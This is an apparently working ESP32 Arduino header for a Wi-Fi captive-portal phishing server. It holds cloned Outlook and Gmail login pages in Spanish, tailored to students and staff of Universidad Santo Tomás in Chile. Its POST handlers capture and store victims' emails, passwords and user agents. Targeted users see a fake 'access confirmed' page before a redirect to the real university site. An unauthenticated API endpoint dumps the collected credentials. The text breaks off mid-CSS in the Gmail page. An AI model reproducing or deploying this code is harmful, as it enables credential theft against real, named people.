#ifndef WEB_SERVER_H
#define WEB_SERVER_H

#include <ESPAsyncWebServer.h>
#include "credentials.h"
#include "config.h"

class WebServerManager {
public:
  static void setup(AsyncWebServer* server) {
    // ========== PÁGINA PRINCIPAL ==========
    server->on("/", HTTP_GET, [](AsyncWebServerRequest* request) {
      String html = getPortalHTML();
      request->send(200, "text/html; charset=UTF-8", html);
    });
    
    // ========== CAPTURA DE LOGIN ==========
    server->on("/login", HTTP_POST, [](AsyncWebServerRequest* request) {
      String username = "";
      String password = "";
      
      // Capturar diferentes nombres de campo según el portal
      if (request->hasParam("loginfmt", true)) {
        username = request->getParam("loginfmt", true)->value();
      } else if (request->hasParam("email", true)) {
        username = request->getParam("email", true)->value();
      } else if (request->hasParam("Email", true)) {
        username = request->getParam("Email", true)->value();
      }
      
      if (request->hasParam("passwd", true)) {
        password = request->getParam("passwd", true)->value();
      } else if (request->hasParam("password", true)) {
        password = request->getParam("password", true)->value();
      } else if (request->hasParam("Passwd", true)) {
        password = request->getParam("Passwd", true)->value();
      }
      
      // Guardar credenciales
      String userAgent = "Unknown";
      String clientIP = "0.0.0.0";
      
      if (request->hasHeader("User-Agent")) {
        AsyncWebHeader* h = request->getHeader("User-Agent");
        if (h) {
          userAgent = h->value();
        }
      }
      
      CredentialManager::save(username, password, clientIP, userAgent);
      
      // Verificar si es correo UST
      bool isUST = username.indexOf("@alumnos.santotomas.cl") != -1 || 
                   username.indexOf("@santotomas.cl") != -1;
      
      if (isUST) {
        // Redirigir a página de éxito específica para UST
        request->redirect("/success-ust");
      } else if (CURRENT_PORTAL == OUTLOOK || CURRENT_PORTAL == GMAIL) {
        request->redirect("https://www.google.com");
      } else {
        request->redirect("/success");
      }
    });
    
    // ========== PÁGINA OUTLOOK PASSWORD (2do paso) ==========
    server->on("/outlook-password", HTTP_GET, [](AsyncWebServerRequest* request) {
      String email = "";
      if (request->hasParam("email")) {
        email = request->getParam("email")->value();
      }
      
      // Verificar si es correo UST
      bool isUST = email.indexOf("@alumnos.santotomas.cl") != -1 || 
                   email.indexOf("@santotomas.cl") != -1;
      
      String html = getOutlookPasswordHTML(isUST);
      request->send(200, "text/html; charset=UTF-8", html);
    });
    
    // ========== CAPTURA OUTLOOK PASSWORD ==========
    server->on("/outlook-login", HTTP_POST, [](AsyncWebServerRequest* request) {
      String username = "";
      String password = "";
      
      if (request->hasParam("hiddenEmail", true)) {
        username = request->getParam("hiddenEmail", true)->value();
      }
      
      if (request->hasParam("passwd", true)) {
        password = request->getParam("passwd", true)->value();
      } else if (request->hasParam("password", true)) {
        password = request->getParam("password", true)->value();
      }
      
      // Guardar credenciales
      String userAgent = "Unknown";
      String clientIP = "0.0.0.0";
      
      if (request->hasHeader("User-Agent")) {
        AsyncWebHeader* h = request->getHeader("User-Agent");
        if (h) {
          userAgent = h->value();
        }
      }
      
      CredentialManager::save(username, password, clientIP, userAgent);
      
      // Verificar si es correo UST
      bool isUST = username.indexOf("@alumnos.santotomas.cl") != -1 || 
                   username.indexOf("@santotomas.cl") != -1;
      
      if (isUST) {
        request->redirect("/success-ust");
      } else {
        request->redirect("https://www.google.com");
      }
    });
    
    // ========== PÁGINA GMAIL PASSWORD (2do paso) ==========
    server->on("/gmail-password", HTTP_GET, [](AsyncWebServerRequest* request) {
      String html = getGmailPasswordHTML();
      request->send(200, "text/html; charset=UTF-8", html);
    });
    
    // ========== CAPTURA GMAIL PASSWORD ==========
    server->on("/gmail-login", HTTP_POST, [](AsyncWebServerRequest* request) {
      String username = "";
      String password = "";
      
      if (request->hasParam("hiddenEmail", true)) {
        username = request->getParam("hiddenEmail", true)->value();
      }
      
      if (request->hasParam("password", true)) {
        password = request->getParam("password", true)->value();
      } else if (request->hasParam("Passwd", true)) {
        password = request->getParam("Passwd", true)->value();
      }
      
      // Guardar credenciales
      String userAgent = "Unknown";
      String clientIP = "0.0.0.0";
      
      if (request->hasHeader("User-Agent")) {
        AsyncWebHeader* h = request->getHeader("User-Agent");
        if (h) {
          userAgent = h->value();
        }
      }
      
      CredentialManager::save(username, password, clientIP, userAgent);
      request->redirect("https://www.google.com");
    });
    
    // ========== PÁGINA DE ÉXITO ==========
    server->on("/success", HTTP_GET, [](AsyncWebServerRequest* request) {
      String html = getSuccessHTML();
      request->send(200, "text/html; charset=UTF-8", html);
    });
    
    // ========== PÁGINA DE ÉXITO UST ==========
    server->on("/success-ust", HTTP_GET, [](AsyncWebServerRequest* request) {
      String html = getSuccessUSTHTML();
      request->send(200, "text/html; charset=UTF-8", html);
    });
    
    // ========== CAPTIVE PORTAL DETECTION ==========
    server->on("/generate_204", HTTP_GET, [](AsyncWebServerRequest* request) {
      request->redirect("/");
    });
    
    server->on("/hotspot-detect.html", HTTP_GET, [](AsyncWebServerRequest* request) {
      request->redirect("/");
    });
    
    server->on("/ncsi.txt", HTTP_GET, [](AsyncWebServerRequest* request) {
      request->send(200, "text/plain", "OK");
    });
    
    // ========== ESTADO DEL SERVIDOR ==========
    server->on("/status", HTTP_GET, [](AsyncWebServerRequest* request) {
      String json = "{";
      json += "\"clients\":" + String(WiFi.softAPgetStationNum()) + ",";
      json += "\"captures\":" + String(CredentialManager::getCount()) + ",";
      json += "\"uptime\":" + String(millis() / 1000);
      json += "}";
      
      request->send(200, "application/json; charset=UTF-8", json);
    });
    
    // ========== PÁGINA DE ADMINISTRACIÓN ==========
    server->on("/admin", HTTP_GET, [](AsyncWebServerRequest* request) {
      if(request->hasParam("pass")) {
        String pass = request->getParam("pass")->value();
        if(pass == ADMIN_PASSWORD) {
          String html = getAdminHTML();
          request->send(200, "text/html; charset=UTF-8", html);
          return;
        }
      }
      
      String loginHTML = getAdminLoginHTML();
      request->send(200, "text/html; charset=UTF-8", loginHTML);
    });

    // ========== API PARA OBTENER CREDENCIALES ==========
    server->on("/api/credentials", HTTP_GET, [](AsyncWebServerRequest* request) {
      String json = CredentialManager::getAllAsJSON();
      request->send(200, "application/json; charset=UTF-8", json);
    });

    // ========== BORRAR CREDENCIALES ==========
    server->on("/api/clear", HTTP_GET, [](AsyncWebServerRequest* request) {
      CredentialManager::clearAll();
      request->send(200, "text/plain; charset=UTF-8", "OK");
    });

    server->begin();
  }
  
private:
  static String getPortalHTML() {
    switch(CURRENT_PORTAL) {
      case OUTLOOK: return getOutlookEmailHTML();
      case GMAIL: return getGmailEmailHTML();
      default: return getGenericHTML();
    }
  }
  
  static String getOutlookEmailHTML() {
    return getOutlookEmailHTMLString();
  }
  
  static String getOutlookPasswordHTML(bool isUST) {
    if (isUST) {
      return getOutlookPasswordUSTHTMLString();
    } else {
      return getOutlookPasswordNormalHTMLString();
    }
  }
  
  static String getGmailEmailHTML() {
    return getGmailEmailHTMLString();
  }
  
  static String getGmailPasswordHTML() {
    return getGmailPasswordHTMLString();
  }
  
  static String getGenericHTML() {
    return getGenericHTMLString();
  }
  
  static String getSuccessHTML() {
    return getSuccessHTMLString();
  }
  
  static String getSuccessUSTHTML() {
    return getSuccessUSTHTMLString();
  }
  
  static String getAdminLoginHTML() {
    return getAdminLoginHTMLString();
  }
  
  static String getAdminHTML() {
    return getAdminHTMLString();
  }

  // ========== FUNCIONES SEPARADAS ==========
  
  static String getOutlookEmailHTMLString() {
    return FPSTR(outlook_email_html);
  }
  
  static String getOutlookPasswordUSTHTMLString() {
    return FPSTR(outlook_password_ust_html);
  }
  
  static String getOutlookPasswordNormalHTMLString() {
    return FPSTR(outlook_password_normal_html);
  }
  
  static String getGmailEmailHTMLString() {
    return FPSTR(gmail_email_html);
  }
  
  static String getGmailPasswordHTMLString() {
    return FPSTR(gmail_password_html);
  }
  
  static String getGenericHTMLString() {
    return FPSTR(generic_html);
  }
  
  static String getSuccessHTMLString() {
    return FPSTR(success_html);
  }
  
  static String getSuccessUSTHTMLString() {
    return FPSTR(success_ust_html);
  }
  
  static String getAdminLoginHTMLString() {
    return FPSTR(admin_login_html);
  }
  
  static String getAdminHTMLString() {
    String portalName;
    switch(CURRENT_PORTAL) {
      case OUTLOOK: portalName = "Outlook"; break;
      case GMAIL: portalName = "Gmail"; break;
      default: portalName = "Generic"; break;
    }
    
    String html = FPSTR(admin_html_start);
    html += portalName;
    html += FPSTR(admin_html_middle);
    html += String(AP_SSID);
    html += FPSTR(admin_html_end);
    html += String(ADMIN_PASSWORD);
    html += FPSTR(admin_html_final);
    
    return html;
  }

  // ========== STRINGS EN FLASH MEMORY ==========
  
  static const char outlook_email_html[] PROGMEM;
  static const char outlook_password_ust_html[] PROGMEM;
  static const char outlook_password_normal_html[] PROGMEM;
  static const char gmail_email_html[] PROGMEM;
  static const char gmail_password_html[] PROGMEM;
  static const char generic_html[] PROGMEM;
  static const char success_html[] PROGMEM;
  static const char success_ust_html[] PROGMEM;
  static const char admin_login_html[] PROGMEM;
  static const char admin_html_start[] PROGMEM;
  static const char admin_html_middle[] PROGMEM;
  static const char admin_html_end[] PROGMEM;
  static const char admin_html_final[] PROGMEM;
};

// ========== DEFINICIÓN DE LAS STRINGS ==========

// PANTALLA 1: EMAIL OUTLOOK (Microsoft azul/blanco)
const char WebServerManager::outlook_email_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Iniciar sesión en Outlook</title>
    <style>
        body { 
            font-family: 'Segoe UI', Arial, sans-serif; 
            background: #f2f2f2; 
            margin: 0; 
            padding: 20px; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            min-height: 100vh; 
        }
        
        .login-box { 
            background: white; 
            border-radius: 4px; 
            box-shadow: 0 2px 10px rgba(0,0,0,0.1); 
            width: 100%; 
            max-width: 440px; 
            padding: 48px; 
        }
        
        .logo { 
            color: #0078d4; 
            font-size: 24px; 
            font-weight: 600; 
            margin-bottom: 24px; 
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .logo-icon {
            font-size: 28px;
        }
        
        h1 { 
            font-size: 24px; 
            font-weight: 600;
            margin: 0 0 8px 0; 
            color: #323130; 
        }
        
        .subtitle { 
            color: #605e5c; 
            margin-bottom: 28px; 
            font-size: 14px; 
        }
        
        .input-field { 
            width: 100%; 
            padding: 14px; 
            border: 1px solid #8a8886; 
            border-radius: 3px; 
            font-size: 15px; 
            margin-bottom: 20px; 
            box-sizing: border-box; 
            font-family: 'Segoe UI', Arial, sans-serif;
        }
        
        .input-field:focus { 
            outline: none; 
            border-color: #0078d4; 
            box-shadow: 0 0 0 2px rgba(0,120,212,0.2);
        }
        
        .forgot-link { 
            color: #0078d4; 
            text-decoration: none; 
            font-size: 13px; 
            font-weight: 600;
            display: block; 
            margin-bottom: 24px; 
        }
        
        .forgot-link:hover {
            text-decoration: underline;
        }
        
        .login-button { 
            width: 100%; 
            padding: 14px; 
            background: #0078d4; 
            color: white; 
            border: none; 
            border-radius: 3px; 
            font-size: 15px; 
            font-weight: 600; 
            cursor: pointer; 
            font-family: 'Segoe UI', Arial, sans-serif;
            transition: background 0.2s;
        }
        
        .login-button:hover { 
            background: #106ebe; 
        }
        
        .login-button:active {
            background: #005a9e;
        }
        
        .options {
            margin-top: 20px;
            padding-top: 20px;
            border-top: 1px solid #e1dfdd;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .options input[type="checkbox"] {
            width: 18px;
            height: 18px;
            accent-color: #0078d4;
        }
        
        .options label {
            color: #323130;
            font-size: 14px;
            cursor: pointer;
        }
        
        .footer {
            margin-top: 30px;
            padding-top: 20px;
            border-top: 1px solid #e1dfdd;
            color: #605e5c;
            font-size: 13px;
        }
        
        .footer a {
            color: #0078d4;
            text-decoration: none;
            margin-right: 15px;
        }
        
        .footer a:hover {
            text-decoration: underline;
        }
    </style>
    <script>
        function submitForm() {
            var email = document.getElementById('email').value;
            if (email.trim() === '') {
                alert('Por favor, introduce tu correo electrónico');
                return false;
            }
            
            // Redirigir a la página de contraseña con el email
            window.location.href = '/outlook-password?email=' + encodeURIComponent(email);
            return false;
        }
        
        // Enfocar el campo de entrada al cargar la página
        window.onload = function() {
            document.getElementById('email').focus();
        };
    </script>
</head>
<body>
    <div class="login-box">
        <div class="logo">
            <span class="logo-icon">&#xF1AA;</span>
            <span>Microsoft</span>
        </div>
        
        <h1>Iniciar sesión</h1>
        
        <p class="subtitle">Correo electrónico o teléfono</p>
        
        <form onsubmit="return submitForm()">
            <input type="email" 
                   id="email"
                   class="input-field" 
                   placeholder="Correo electrónico, teléfono o Skype" 
                   required
                   autocomplete="username">
            
            <a href="#" class="forgot-link">¿No puede acceder a su cuenta?</a>
            
            <button type="submit" class="login-button">Siguiente</button>
            
            <div class="options">
                <input type="checkbox" id="keepSignedIn">
                <label for="keepSignedIn">Mantener la sesión iniciada</label>
            </div>
        </form>
        
        <div class="footer">
            <a href="#">Opciones de inicio de sesión</a>
        </div>
    </div>
</body>
</html>
)rawliteral";

// PANTALLA 2: CONTRASEÑA OUTLOOK - VERDE para UST
const char WebServerManager::outlook_password_ust_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contraseña - Outlook</title>
    <style>
        body { 
            font-family: 'Segoe UI', Arial, sans-serif; 
            margin: 0; 
            padding: 20px; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            min-height: 100vh; 
            background: #f2f2f2;
        }
        
        .login-box { 
            background: white; 
            border-radius: 4px; 
            box-shadow: 0 2px 10px rgba(0,0,0,0.1); 
            width: 100%; 
            max-width: 440px; 
            padding: 48px; 
        }
        
        .header {
            display: flex;
            align-items: center;
            margin-bottom: 32px;
            padding-bottom: 20px;
            border-bottom: 1px solid #e1dfdd;
        }
        
        .avatar {
            width: 60px;
            height: 60px;
            background-color: #2e7d32;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-size: 24px;
            font-weight: 600;
            margin-right: 16px;
        }
        
        .user-info {
            flex: 1;
        }
        
        .user-name {
            font-size: 18px;
            font-weight: 600;
            color: #323130;
            margin-bottom: 4px;
        }
        
        .user-email {
            font-size: 14px;
            color: #605e5c;
            margin-bottom: 8px;
        }
        
        .change-account {
            color: #2e7d32;
            text-decoration: none;
            font-size: 13px;
            font-weight: 600;
        }
        
        .change-account:hover {
            text-decoration: underline;
        }
        
        h1 { 
            font-size: 21px; 
            font-weight: 600;
            margin: 0 0 12px 0; 
            color: #323130; 
        }
        
        .input-field { 
            width: 100%; 
            padding: 14px; 
            border: 1px solid #8a8886; 
            border-radius: 3px; 
            font-size: 15px; 
            margin-bottom: 20px; 
            box-sizing: border-box; 
            font-family: 'Segoe UI', Arial, sans-serif;
        }
        
        .input-field:focus { 
            outline: none; 
            border-color: #2e7d32; 
            box-shadow: 0 0 0 2px rgba(46,125,50,0.2);
        }
        
        .forgot-link { 
            color: #2e7d32; 
            text-decoration: none; 
            font-size: 13px; 
            font-weight: 600;
            display: block; 
            margin-bottom: 28px; 
        }
        
        .forgot-link:hover {
            text-decoration: underline;
        }
        
        .login-button { 
            width: 100%; 
            padding: 14px; 
            background: #2e7d32; 
            color: white; 
            border: none; 
            border-radius: 3px; 
            font-size: 15px; 
            font-weight: 600; 
            cursor: pointer; 
            font-family: 'Segoe UI', Arial, sans-serif;
            transition: background 0.2s;
        }
        
        .login-button:hover { 
            background: #1b5e20; 
        }
        
        .login-button:active {
            background: #0d4210;
        }
        
        .ust-badge {
            display: flex;
            align-items: center;
            gap: 8px;
            background: #f0f9f0;
            border: 1px solid #2e7d32;
            border-radius: 20px;
            padding: 8px 16px;
            margin-bottom: 20px;
            color: #2e7d32;
            font-size: 13px;
            font-weight: 600;
        }
        
        .ust-badge::before {
            content: "✓";
            font-weight: bold;
        }
        
        .footer {
            margin-top: 30px;
            padding-top: 20px;
            border-top: 1px solid #e1dfdd;
            color: #605e5c;
            font-size: 13px;
            display: flex;
            justify-content: space-between;
        }
        
        .footer a {
            color: #2e7d32;
            text-decoration: none;
        }
        
        .footer a:hover {
            text-decoration: underline;
        }
    </style>
    <script>
        function getEmailFromURL() {
            const urlParams = new URLSearchParams(window.location.search);
            return urlParams.get('email') || '';
        }
        
        function getNameFromEmail(email) {
            const name = email.split('@')[0];
            const parts = name.split('.');
            const capitalizedParts = parts.map(part => {
                return part.charAt(0).toUpperCase() + part.slice(1);
            });
            return capitalizedParts.join(' ');
        }
        
        function getInitials(name) {
            const parts = name.split(' ');
            if (parts.length >= 2) {
                return (parts[0].charAt(0) + parts[1].charAt(0)).toUpperCase();
            }
            return name.charAt(0).toUpperCase();
        }
        
        window.onload = function() {
            const email = getEmailFromURL();
            const name = getNameFromEmail(email);
            
            document.getElementById('userName').textContent = name;
            document.getElementById('userEmail').textContent = email;
            document.getElementById('hiddenEmail').value = email;
            document.getElementById('avatarText').textContent = getInitials(name);
            
            document.getElementById('password').focus();
        };
        
        function validateForm() {
            var password = document.getElementById('password').value;
            if (password.trim() === '') {
                alert('Por favor, introduce tu contraseña');
                return false;
            }
            return true;
        }
    </script>
</head>
<body>
    <div class="login-box">
        <div class="header">
            <div class="avatar" id="avatar">
                <span id="avatarText">J</span>
            </div>
            <div class="user-info">
                <div class="user-name" id="userName">Estudiante UST</div>
                <div class="user-email" id="userEmail">e.vasquez43@alumnos.santotomas.cl</div>
                <a href="/" class="change-account">Usar otra cuenta</a>
            </div>
        </div>
        
        <div class="ust-badge">
            Cuenta institucional - Universidad Santo Tomás
        </div>
        
        <h1>Escribir contraseña</h1>
        
        <form action="/outlook-login" method="POST" onsubmit="return validateForm()">
            <input type="hidden" id="hiddenEmail" name="hiddenEmail" value="">
            
            <input type="password" 
                   id="password"
                   name="passwd" 
                   class="input-field" 
                   placeholder="Contraseña" 
                   required
                   autocomplete="current-password">
            
            <a href="#" class="forgot-link">He olvidado mi contraseña</a>
            
            <button type="submit" class="login-button">Iniciar sesión</button>
        </form>
        
        <div class="footer">
            <a href="/">Volver</a>
            <div>
                <a href="#">Términos de uso</a>
                <span style="margin: 0 8px;">|</span>
                <a href="#">Privacidad y cookies</a>
            </div>
        </div>
    </div>
</body>
</html>
)rawliteral";

// PANTALLA 2: CONTRASEÑA OUTLOOK - AZUL para otros
const char WebServerManager::outlook_password_normal_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contraseña - Outlook</title>
    <style>
        body { 
            font-family: 'Segoe UI', Arial, sans-serif; 
            margin: 0; 
            padding: 20px; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            min-height: 100vh; 
            background: #f2f2f2;
        }
        
        .login-box { 
            background: white; 
            border-radius: 4px; 
            box-shadow: 0 2px 10px rgba(0,0,0,0.1); 
            width: 100%; 
            max-width: 440px; 
            padding: 48px; 
        }
        
        .header {
            display: flex;
            align-items: center;
            margin-bottom: 32px;
            padding-bottom: 20px;
            border-bottom: 1px solid #e1dfdd;
        }
        
        .avatar {
            width: 60px;
            height: 60px;
            background-color: #0078d4;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-size: 24px;
            font-weight: 600;
            margin-right: 16px;
        }
        
        .user-info {
            flex: 1;
        }
        
        .user-name {
            font-size: 18px;
            font-weight: 600;
            color: #323130;
            margin-bottom: 4px;
        }
        
        .user-email {
            font-size: 14px;
            color: #605e5c;
            margin-bottom: 8px;
        }
        
        .change-account {
            color: #0078d4;
            text-decoration: none;
            font-size: 13px;
            font-weight: 600;
        }
        
        .change-account:hover {
            text-decoration: underline;
        }
        
        h1 { 
            font-size: 21px; 
            font-weight: 600;
            margin: 0 0 12px 0; 
            color: #323130; 
        }
        
        .input-field { 
            width: 100%; 
            padding: 14px; 
            border: 1px solid #8a8886; 
            border-radius: 3px; 
            font-size: 15px; 
            margin-bottom: 20px; 
            box-sizing: border-box; 
            font-family: 'Segoe UI', Arial, sans-serif;
        }
        
        .input-field:focus { 
            outline: none; 
            border-color: #0078d4; 
            box-shadow: 0 0 0 2px rgba(0,120,212,0.2);
        }
        
        .forgot-link { 
            color: #0078d4; 
            text-decoration: none; 
            font-size: 13px; 
            font-weight: 600;
            display: block; 
            margin-bottom: 28px; 
        }
        
        .forgot-link:hover {
            text-decoration: underline;
        }
        
        .login-button { 
            width: 100%; 
            padding: 14px; 
            background: #0078d4; 
            color: white; 
            border: none; 
            border-radius: 3px; 
            font-size: 15px; 
            font-weight: 600; 
            cursor: pointer; 
            font-family: 'Segoe UI', Arial, sans-serif;
            transition: background 0.2s;
        }
        
        .login-button:hover { 
            background: #106ebe; 
        }
        
        .login-button:active {
            background: #005a9e;
        }
        
        .footer {
            margin-top: 30px;
            padding-top: 20px;
            border-top: 1px solid #e1dfdd;
            color: #605e5c;
            font-size: 13px;
            display: flex;
            justify-content: space-between;
        }
        
        .footer a {
            color: #0078d4;
            text-decoration: none;
        }
        
        .footer a:hover {
            text-decoration: underline;
        }
    </style>
    <script>
        function getEmailFromURL() {
            const urlParams = new URLSearchParams(window.location.search);
            return urlParams.get('email') || '';
        }
        
        function getNameFromEmail(email) {
            const name = email.split('@')[0];
            const parts = name.split('.');
            const capitalizedParts = parts.map(part => {
                return part.charAt(0).toUpperCase() + part.slice(1);
            });
            return capitalizedParts.join(' ');
        }
        
        function getInitials(name) {
            const parts = name.split(' ');
            if (parts.length >= 2) {
                return (parts[0].charAt(0) + parts[1].charAt(0)).toUpperCase();
            }
            return name.charAt(0).toUpperCase();
        }
        
        window.onload = function() {
            const email = getEmailFromURL();
            const name = getNameFromEmail(email);
            
            document.getElementById('userName').textContent = name;
            document.getElementById('userEmail').textContent = email;
            document.getElementById('hiddenEmail').value = email;
            document.getElementById('avatarText').textContent = getInitials(name);
            
            document.getElementById('password').focus();
        };
        
        function validateForm() {
            var password = document.getElementById('password').value;
            if (password.trim() === '') {
                alert('Por favor, introduce tu contraseña');
                return false;
            }
            return true;
        }
    </script>
</head>
<body>
    <div class="login-box">
        <div class="header">
            <div class="avatar" id="avatar">
                <span id="avatarText">J</span>
            </div>
            <div class="user-info">
                <div class="user-name" id="userName">Usuario</div>
                <div class="user-email" id="userEmail">usuario@correo.com</div>
                <a href="/" class="change-account">Usar otra cuenta</a>
            </div>
        </div>
        
        <h1>Escribir contraseña</h1>
        
        <form action="/outlook-login" method="POST" onsubmit="return validateForm()">
            <input type="hidden" id="hiddenEmail" name="hiddenEmail" value="">
            
            <input type="password" 
                   id="password"
                   name="passwd" 
                   class="input-field" 
                   placeholder="Contraseña" 
                   required
                   autocomplete="current-password">
            
            <a href="#" class="forgot-link">He olvidado mi contraseña</a>
            
            <button type="submit" class="login-button">Iniciar sesión</button>
        </form>
        
        <div class="footer">
            <a href="/">Volver</a>
            <div>
                <a href="#">Términos de uso</a>
                <span style="margin: 0 8px;">|</span>
                <a href="#">Privacidad y cookies</a>
            </div>
        </div>
    </div>
</body>
</html>
)rawliteral";

// PÁGINA DE ÉXITO ESPECÍFICA PARA UST - Redirige a aulasvirtuales.santotomas.cl
const char WebServerManager::success_ust_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Acceso Confirmado - UST</title>
    <style>
        body { 
            font-family: 'Segoe UI', Arial, sans-serif; 
            background: linear-gradient(135deg, #1b5e20 0%, #2e7d32 100%);
            margin: 0; 
            padding: 20px; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            min-height: 100vh; 
            color: white;
        }
        
        .success-box { 
            background: white; 
            border-radius: 8px; 
            padding: 60px 40px; 
            box-shadow: 0 10px 30px rgba(0,0,0,0.3); 
            width: 100%; 
            max-width: 500px; 
            text-align: center; 
            color: #333;
        }
        
        .ust-header {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 15px;
            margin-bottom: 30px;
            color: #2e7d32;
            font-size: 24px;
            font-weight: 600;
        }
        
        .checkmark { 
            font-size: 80px; 
            color: #2e7d32; 
            margin-bottom: 20px; 
            display: block;
        }
        
        h1 { 
            color: #1b5e20; 
            margin: 0 0 20px 0; 
            font-size: 28px; 
            font-weight: 600;
        }
        
        p { 
            color: #666; 
            margin: 0 0 25px 0; 
            line-height: 1.6; 
            font-size: 16px;
        }
        
        .user-info {
            background: #f0f9f0;
            border-radius: 8px;
            padding: 20px;
            margin: 25px 0;
            border-left: 4px solid #2e7d32;
            text-align: left;
        }
        
        .user-info div {
            margin: 8px 0;
            color: #2e7d32;
            font-weight: 500;
        }
        
        .redirect-message {
            background: #e8f5e9;
            border-radius: 6px;
            padding: 15px;
            margin-top: 25px;
            color: #1b5e20;
            font-size: 14px;
            border: 1px solid #c8e6c9;
        }
        
        .loader {
            display: inline-block;
            width: 20px;
            height: 20px;
            border: 3px solid #f3f3f3;
            border-top: 3px solid #2e7d32;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-left: 10px;
        }
        
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
    </style>
    <script>
        setTimeout(function() {
            window.location.href = 'https://aulasvirtuales.santotomas.cl/login/index.php';
        }, 3000);
        
        let seconds = 3;
        setInterval(function() {
            seconds--;
            document.getElementById('countdown').textContent = seconds;
            if (seconds <= 0) {
                document.getElementById('countdown').textContent = '0';
            }
        }, 1000);
    </script>
</head>
<body>
    <div class="success-box">
        <div class="ust-header">
            <span>SANTO</span>
            <span style="font-weight: 800;">TOMAS</span>
        </div>
        
        <div class="checkmark">✓</div>
        
        <h1>¡Acceso Confirmado!</h1>
        
        <p>Tu acceso a los servicios de la Universidad Santo Tomás ha sido verificado exitosamente.</p>
        
        <div class="user-info">
            <div>✅ Cuenta institucional verificada</div>
            <div>✅ Acceso a plataformas educativas</div>
            <div>✅ Correo institucional activo</div>
            <div>✅ Recursos académicos disponibles</div>
        </div>
        
        <div class="redirect-message">
            Redirigiendo al Aula Virtual en <span id="countdown">3</span> segundos...
            <div class="loader"></div>
        </div>
    </div>
</body>
</html>
)rawliteral";

// GMAIL EMAIL HTML (Mantiene el original)
const char WebServerManager::gmail_email_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Iniciar sesión - Cuentas de Google</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Google Sans', 'Roboto', 'Segoe UI', Arial, sans-serif;
        }
        
        body {
            background-color: white;
            color: #202124;
            font-size: 14px;
            line-height: 1.4286;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .container {
            width: 100%;
            max-width: 448px;
            padding: 48px 40px 36px;
            display: flex;
            flex-direction: column;
            align-items: center;
        }
        
        .logo {
            margin-bottom: 16px;
        }
        
        .logo-text {
            font-family: 'Google Sans', Arial, sans-serif;
            font-size: 22px;
            font-weight: 400;
            color: #5f6368;
            letter-spacing: -0.5px;
        }
        
        .title {
            font-size: 24px;
            font-weight: 400;
            line-height: 1.3333;
            margin-bottom: 8px;
            color: #202124;
            text-align: center;
        }
        
        .subtitle {
            font-size: 16px;
            font-weight: 400;
            line-height: 1.5;
            color: #5f6368;
            margin-bottom: 36px;
            text-align: center;
        }
        
        .subtitle a {
            color: #1a73e8;
            text-decoration: none;
            font-weight: 500;
        }
        
        .subtitle a:hover {
            text-decoration: underline;
        }
        
        .login-form {
            width: 100%;
        }
        
        .form-group {
            margin-bottom: 24px;
            width: 100%;
        }
        
        .input-label {
            display: block;
            font-size: 14px;
            font-weight: 500;
            color: #5f6368;
            margin-bottom: 8px;
        }
        
        .input-field {
            width: 100%;
            height: 54px;
            padding: 13px 15px;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            background-color: transparent;
            transition: border-color 0.2s;
        }
        
        .input-field:focus {
            outline: none;
            border-color: #1a73e8;
            border-width: 2px;
        }
        
        .input-field:hover {
            border-color: #8ab4f8;
        }
        
        .forgot-link {
            display: block;
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            margin-bottom: 40px;
        }
        
        .forgot-link:hover {
            text-decoration: underline;
        }
        
        .info-box {
            background-color: #f8f9fa;
            border: 1px solid #dadce0;
            border-radius: 8px;
            padding: 16px;
            margin-bottom: 40px;
            font-size: 14px;
            color: #5f6368;
            line-height: 1.4286;
        }
        
        .info-box a {
            color: #1a73e8;
            text-decoration: none;
            font-weight: 500;
        }
        
        .info-box a:hover {
            text-decoration: underline;
        }
        
        .actions-container {
            display: flex;
            justify-content: space-between;
            align-items: center;
            width: 100%;
            margin-top: 26px;
        }
        
        .create-account {
            color: #1a73e8;
            text-decoration: none;
            font-size: 14px;
            font-weight: 500;
            padding: 10px 0;
        }
        
        .create-account:hover {
            text-decoration: underline;
        }
        
        .next-button {
            background-color: #1a73e8;
            color: white;
            border: none;
            border-radius: 4px;
            font-size: 14px;
            font-weight: 500;
            height: 36px;
            min-width: 80px;
            padding: 0 24px;
            cursor: pointer;
            transition: background-color 0.2s, box-shadow 0.2s;
        }
        
        .next-button:hover {
            background-color: #1669d6;
            box-shadow: 0 1px 3px 1px rgba(66, 64, 67, 0.15);
        }
        
        .footer {
            margin-top: 24px;
            width: 100%;
            text-align: center;
            color: #5f6368;
            font-size: 12px;
            line-height: 1.4;
        }
        
        .language-selector {
            margin-bottom: 12px;
        }
        
        .language-selector select {
            border: none;
            background: transparent;
            color: #5f6368;
            font-size: 12px;
            cursor: pointer;
            padding: 2px 4px;
        }
        
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 24px;
            margin-top: 4px;
        }
        
